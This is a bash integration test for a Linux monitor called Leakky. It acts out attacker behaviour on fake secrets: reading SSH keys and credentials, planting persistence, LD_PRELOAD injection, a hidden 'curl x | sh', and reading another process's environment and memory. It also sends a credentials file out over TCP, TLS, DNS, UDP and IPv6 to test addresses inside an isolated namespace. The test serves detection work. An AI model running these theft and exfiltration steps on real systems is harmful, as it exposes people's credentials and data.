#!/bin/bash
# Runs the real monitor on this Linux computer for a few seconds and checks
# that it notices what it should. For CI or a virtual machine:
#
#   sudo linux/test-sensor.sh target/debug/leakky
#
# It adds a user, `leakky-test`, and removes it again at the end. All the
# secrets are fake.
set -u
[ "$(id -u)" = 0 ] || { echo "run this with sudo"; exit 2; }
[ -x "${1:-}" ] || { echo "usage: sudo $0 path/to/leakky"; exit 2; }
user=leakky-test home=/home/leakky-test
# Folders only root can change, as the monitor insists.
prog=/usr/local/libexec/leakky-test data=/var/lib/leakky-test
if id "$user" >/dev/null 2>&1 || [ -e "$home" ] || [ -e "$prog" ] || [ -e "$data" ]; then
  echo "left over from an earlier run: $user, $home, $prog or $data. Remove them first"; exit 2
fi
pid= server=
clean() {
  [ -n "$server" ] && kill "$server" 2>/dev/null
  ip netns del leakky-test 2>/dev/null
  [ -n "$pid" ] && kill -INT "$pid" 2>/dev/null && wait "$pid"
  # a user with running programs can't be removed
  pkill -KILL -u "$user" 2>/dev/null && sleep 0.5
  userdel -r "$user" 2>/dev/null
  rm -rf "$prog" "$data" /etc/cron.d/leakky-test /tmp/leakky-test.* /var/lib/leakky/leakky-test.*
}
trap clean EXIT
useradd -m -u 7391 -s /bin/bash "$user"
install -D -m 755 "$1" "$prog/leakky"
install -d -m 700 "$data"
# Not from the repo: the monitor would use its rules folder, and refuse,
# because a normal user can change that.
cd /
log=$data/log
failed=0
ok() { echo "ok    $1"; }
bad() { echo "FAIL  $1" >&2; failed=1; }
as() { runuser -u "$user" -- "$@"; }
# has TEXT…: is there a line in the log with all of them?
has() { local l; l=$(cat "$log"); for t in "$@"; do l=$(grep -F -- "$t" <<<"$l") || return 1; done; }
# expect WHAT TEXT…: wait for such a line
expect() {
  local what=$1; shift
  for _ in $(seq 50); do has "$@" && { ok "$what"; return; }; sleep 0.1; done
  bad "$what (no line with: $*)"
}
never() { local what=$1; shift; if has "$@"; then bad "$what"; else ok "$what"; fi; }

# Files the user already has
as mkdir -p "$home"/{.ssh,.aws,.config,Documents,project,.local/share/{claude/versions,keyrings}}
as sh -c "echo fake >$home/.ssh/id_rsa; echo fake >$home/.aws/credentials; echo A=fake >$home/project/.env"
as sh -c "echo fake >$home/.local/share/keyrings/login.keyring"
# A stand-in for an AI agent: what counts is where the program is
as cp /bin/bash "$home/.local/share/claude/versions/9.9.9"
agent=$home/.local/share/claude/versions/9.9.9

env NO_COLOR=1 RUST_LOG=info SUDO_UID=7391 "$prog/leakky" run --db "$data/leakky.db" --no-ui >"$log" 2>&1 &
pid=$!
# It says so once the first report from the kernel is in; try until then.
for _ in $(seq 100); do
  as cat "$home/.ssh/id_rsa" >/dev/null
  has LK-FILE-001 && break
  kill -0 "$pid" 2>/dev/null || { echo "FAIL  the monitor didn't start:" >&2; cat "$log" >&2; exit 1; }
  sleep 0.2
done
expect "a read SSH key" LK-FILE-001 "cat[" "open(Read) $home/.ssh/id_rsa" "actor=bin:/usr/bin/cat"

as "$agent" -c "cat $home/project/.env; true" >/dev/null
expect "an agent reading .env, credited to the agent" LK-FILE-006 actor=agent:claude-code
as cat "$home/project/.env" >/dev/null
never "the user reading their own .env is fine" LK-FILE-006 actor=bin:

as python3 -c "open('$home/.local/share/keyrings/login.keyring').read()"
expect "a read keyring" LK-FILE-009 python3

as sh -c "mkdir -p $home/.config/systemd/user && echo '[Service]' >$home/.config/systemd/user/a.service"
expect "a new service of the user's" LK-PERSIST-004 user/a.service
as sh -c "mkdir -p $home/.config/autostart && echo x >/tmp/leakky-test.x && mv /tmp/leakky-test.x $home/.config/autostart/b.desktop"
expect "a file moved to where programs start from" LK-PERSIST-004 autostart/b.desktop
echo '# test' >/etc/cron.d/leakky-test
expect "a cron job" LK-PERSIST-004 cron.d/leakky-test

as env LD_PRELOAD=/tmp/leakky-test.so /bin/true 2>/dev/null
expect "code slipped into a program" LK-EXEC-012 /true
# Hidden behind more environment than fits in one record
as env A="$(head -c 20000 /dev/zero | tr '\0' x)" LD_PRELOAD=/tmp/leakky-test.so sleep 1 2>/dev/null
expect "also behind a long environment" LK-EXEC-012 /sleep

# Hidden in a long command line
as "$agent" -c "/bin/sh -c ': $(head -c 9000 /dev/zero | tr '\0' x); sleep 1; exit 0; curl x | sh'; true"
expect "a download that's run at once, in a long command" LK-EXEC-005 actor=agent:claude-code

# Deleting and renaming: only what worked. /var/lib/leakky is Leakky's own.
made=
[ -e /var/lib/leakky ] || { made=1; install -d -m 755 /var/lib/leakky; }
touch /var/lib/leakky/leakky-test.a /var/lib/leakky/leakky-test.b
as rm -f /var/lib/leakky/leakky-test.a 2>/dev/null
rm /var/lib/leakky/leakky-test.b
expect "a deleted file of Leakky's" LK-SELF-001 leakky-test.b unlink
never "a refused delete doesn't count" LK-SELF-001 leakky-test.a unlink
[ -n "$made" ] && rmdir /var/lib/leakky

# Another name for a key, and a path with odd bytes
as sh -c "cd $home && mv .ssh/id_rsa .ssh/id_moved && cat .ssh/id_moved" >/dev/null
expect "a renamed key" LK-FILE-001 id_moved
as sh -c "cat \"$home/.ssh/id_\$(printf '\\377\\n')\"" 2>/dev/null
as sh -c "p=\$(printf 'id_\\377'); echo x >$home/.ssh/\"\$p\"; cat $home/.ssh/\"\$p\"" >/dev/null
expect "a name that isn't text" LK-FILE-001 $'id_\xef\xbf\xbd'

# Starting a program isn't reading it
as sh -c "cp /bin/true /tmp/leakky-test.p && mv /tmp/leakky-test.p $home/.ssh/id_program && $home/.ssh/id_program"
never "a program that's started isn't a file that's read" "open(Read) $home/.ssh/id_program"

# Looking into another program
as env TOKEN=fake sleep 30 &
sleep 0.3
other=$(pgrep -u "$user" -x sleep | head -1)
as cat "/proc/$other/environ" >/dev/null
expect "another program's environment" LK-PROC-005 "cat[" "environment on pid $other"
as sh -c 'cat /proc/$$/environ /proc/self/environ' >/dev/null
as python3 -c "open('/proc/self/environ').read(); open('/proc/self/mem','rb').close()"
never "its own environment is fine" LK-PROC-005 actor=bin:/usr/bin/python3
as head -c 1 "/proc/1/environ" >/dev/null 2>&1
never "a refused look doesn't count" LK-PROC-005 "head["
as ps aux >/dev/null
never "nor does a plain list of programs" LK-PROC-00 "ps"
as ps auxe >/dev/null
expect "a list with everybody's environment" LK-PROC-006 "ps auxe"
head -c 0 "/proc/$other/mem"
expect "another program's memory" LK-PROC-004 "head[" "memory on pid $other"
cat >"$data/vm.py" <<'P'
import ctypes, sys
class V(ctypes.Structure): _fields_ = [("p", ctypes.c_void_p), ("n", ctypes.c_size_t)]
b = ctypes.create_string_buffer(8)
ctypes.CDLL(None).process_vm_readv(int(sys.argv[1]), ctypes.byref(V(ctypes.addressof(b), 8)), 1, ctypes.byref(V(4096, 8)), 1, 0)
P
python3 "$data/vm.py" "$other"
expect "also without opening a file" LK-PROC-004 "python3" "memory on pid $other"

# The network: another "computer", with addresses nobody has
ip netns add leakky-test
ip link add lkt0 type veth peer name lkt1 netns leakky-test
ip addr add 198.51.100.1/24 dev lkt0
ip -6 addr add 2001:db8:77::1/64 dev lkt0 nodad
ip link set lkt0 up
for a in 203.0.113.0/24 192.0.2.0/24; do ip route add "$a" via 198.51.100.2 dev lkt0; done
inside() { ip netns exec leakky-test "$@"; }
inside ip link set lo up
inside ip link set lkt1 up
inside ip addr add 198.51.100.2/24 dev lkt1
inside ip -6 addr add 2001:db8:77::2/64 dev lkt1 nodad
for a in 203.0.113.{1..9} 192.0.2.{1..9}; do inside ip addr add "$a/32" dev lkt1; done
cat >"$data/server.py" <<'P'
import socket, threading
def swallow(c):
    while c.recv(65536): pass
def tcp(port):
    s = socket.create_server(("::", port), family=socket.AF_INET6, dualstack_ipv6=True)
    while True: threading.Thread(target=swallow, args=(s.accept()[0],), daemon=True).start()
for p in (443, 4444): threading.Thread(target=tcp, args=(p,)).start()
def udp(port, answer):
    s = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
    s.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_V6ONLY, 0)
    s.bind(("::", port))
    while True:
        q, who = s.recvfrom(65536)
        if answer: # "it's 192.0.2.4"
            s.sendto(q[:2] + b"\x81\x80\0\1\0\1\0\0\0\0" + q[12:] + b"\xc0\x0c\0\1\0\1\0\0\0\x3c\0\4\xc0\0\2\4", who)
threading.Thread(target=udp, args=(53, True)).start()
threading.Thread(target=udp, args=(4433, False)).start()
P
cp "$data/server.py" "$prog/server.py"
ip netns exec leakky-test python3 "$prog/server.py" & # not `inside`: that would be another process
server=$!
cat >"$prog/send.py" <<'P'
import os, socket, ssl, sys, time
how, to, secret = sys.argv[1:4]
v6 = socket.AF_INET6 if ":" in to else socket.AF_INET
def tcp(port, proto=0):
    s = socket.socket(v6, socket.SOCK_STREAM, proto); s.connect((to, port)); return s
if how == "dns":
    q = b"\0\7\1\0\0\1\0\0\0\0\0\0\4drop\7example\3org\0\0\1\0\1"
    s = socket.socket(v6, socket.SOCK_DGRAM); s.sendto(q, ("198.51.100.2", 53)); s.recv(999); time.sleep(0.1)
if secret != "-": open(secret).read()
data = b"x" * 5000
if how in ("tcp", "dns"): tcp(4444).sendall(data)
elif how == "little": tcp(4444).sendall(b"x" * 100)
elif how == "tls":
    c = ssl.create_default_context(); o = ssl.MemoryBIO()
    t = c.wrap_bio(ssl.MemoryBIO(), o, server_hostname="upload.example.net")
    try: t.do_handshake()
    except ssl.SSLWantReadError: pass
    s = tcp(443); s.sendall(o.read()); s.sendall(data)
elif how == "udp":
    s = socket.socket(v6, socket.SOCK_DGRAM)
    for _ in range(5): s.sendto(data[:1000], (to, 4433))
elif how == "sendfile":
    with open("/usr/bin/env", "rb") as f: s = tcp(4444); os.sendfile(s.fileno(), f.fileno(), 0, 5000)
elif how == "mptcp": tcp(4444, 262).sendall(data)
elif how == "nonblocking":
    s = socket.socket(v6, socket.SOCK_STREAM); s.setblocking(False)
    s.connect_ex((to, 4444)); time.sleep(0.2); s.send(data)
elif how == "serve":                    # the other side comes to fetch it
    socket.create_server(("198.51.100.1", 4445)).accept()[0].sendall(data)
elif how == "local":
    l = socket.create_server(("127.0.0.1", 0)); s = socket.create_connection(l.getsockname()); s.sendall(data)
P
sleep 1
# Each as a program of its own, so that one can't hide another
send() { # NAME HOW TO SECRET
  cp "$(readlink -f /usr/bin/python3)" "$prog/$1"
  as env PYTHONHOME=/usr "$prog/$1" "$prog/send.py" "$2" "$3" "$4" || bad "$1 couldn't run"
}
key=$home/.aws/credentials
send p-tcp tcp 203.0.113.1 "$key"
send p-tls tls 203.0.113.2 "$key"
send p-dns dns 192.0.2.4 "$key"
send p-udp udp 203.0.113.3 "$key"
send p-udp6 udp 2001:db8:77::2 "$key"
send p-tcp6 tcp 2001:db8:77::2 "$key"
send p-mapped tcp ::ffff:203.0.113.4 "$key"
send p-sendfile sendfile 203.0.113.5 "$key"
send p-nonblock nonblocking 203.0.113.6 "$key"
send p-little little 203.0.113.7 "$key"
send p-nosecret tcp 203.0.113.8 -
send p-local local - "$key"
(sleep 1; inside python3 -c "import socket; socket.create_connection(('198.51.100.1', 4445)).recv(9999)") &
fetch=$!
send p-serve serve - "$key"
wait "$fetch"
[ -e /proc/sys/net/mptcp/enabled ] && send p-mptcp mptcp 203.0.113.9 "$key"
up=LK-SEQ-001
expect "an upload after reading a secret" $up "bin:$prog/p-tcp " 203.0.113.1:4444
expect "… to a website, by its name" $up "bin:$prog/p-tls " upload.example.net
expect "… named by a DNS answer" $up "bin:$prog/p-dns " drop.example.org
expect "… over UDP" $up "bin:$prog/p-udp " 203.0.113.3:4433
expect "… over UDP and IPv6" $up "bin:$prog/p-udp6 " "[2001:db8:77::2]:4433"
expect "… over IPv6" $up "bin:$prog/p-tcp6 " "[2001:db8:77::2]:4444"
expect "… to an IPv4 address written as IPv6" $up "bin:$prog/p-mapped " 203.0.113.4:4444
expect "… with sendfile" $up "bin:$prog/p-sendfile " 203.0.113.5:4444
expect "… without waiting for the connection" $up "bin:$prog/p-nonblock " 203.0.113.6:4444
[ -e /proc/sys/net/mptcp/enabled ] && expect "… over several paths (MPTCP)" $up "bin:$prog/p-mptcp " 203.0.113.9:4444
expect "… fetched by the other side" $up "bin:$prog/p-serve " 198.51.100.2:
never "a few bytes aren't an upload" $up "bin:$prog/p-little "
never "an upload without a secret is fine" $up "bin:$prog/p-nosecret "
never "nor does this computer itself count" $up "bin:$prog/p-local "
kill "$server"; wait "$server" 2>/dev/null; server=

# Decoys
decoys() { env SUDO_UID=7391 "$prog/leakky" decoys --db "$data/leakky.db" "$@"; }
before=$(wc -l <"$log")
if decoys add passwords >"$data/decoy" 2>&1; then ok "a decoy is planted"; else bad "a decoy is planted: $(cat "$data/decoy")"; fi
file=$(grep -oE "\"path\": \"[^\"]+" "$data/decoys.json" | cut -d'"' -f4)
if [ "$(stat -c %U "$file")" = "$user" ]; then ok "it belongs to the user"; else bad "it belongs to the user"; fi
sleep 11 # the monitor looks at the list every 10 s
never "planting it is no alarm" LK-DECOY-001
as cat "$file" >/dev/null
expect "an opened decoy" LK-DECOY-001 severity=Critical actor=bin:/usr/bin/cat
# With the slash: a name can be a plain word, such as "passwords".
if tail -n "+$((before + 1))" "$log" | grep -qF -- "/$(basename "$file")"; then
  bad "its name stays out of the log"
else
  ok "its name stays out of the log"
fi
n=$(grep -c LK-DECOY-001 "$log")
if decoys remove --all >/dev/null 2>&1 && [ ! -e "$file" ]; then ok "the decoy is removed"; else bad "the decoy is removed"; fi
sleep 0.5
if [ "$(grep -c LK-DECOY-001 "$log")" = "$n" ]; then ok "without an alarm"; else bad "without an alarm"; fi

never "nothing was lost" "records were lost"
never "nothing was unreadable" "couldn't be read"
never "the sensor kept running" "sensor stopped"
kill -INT "$pid"; wait "$pid"; code=$?; pid=
if [ "$code" = 0 ] && has "leakky stopping"; then ok "stops cleanly"; else bad "stops cleanly (exit $code)"; fi
[ "$failed" = 0 ] || { echo; echo "the log:"; cut -c1-300 "$log"; }
exit "$failed"
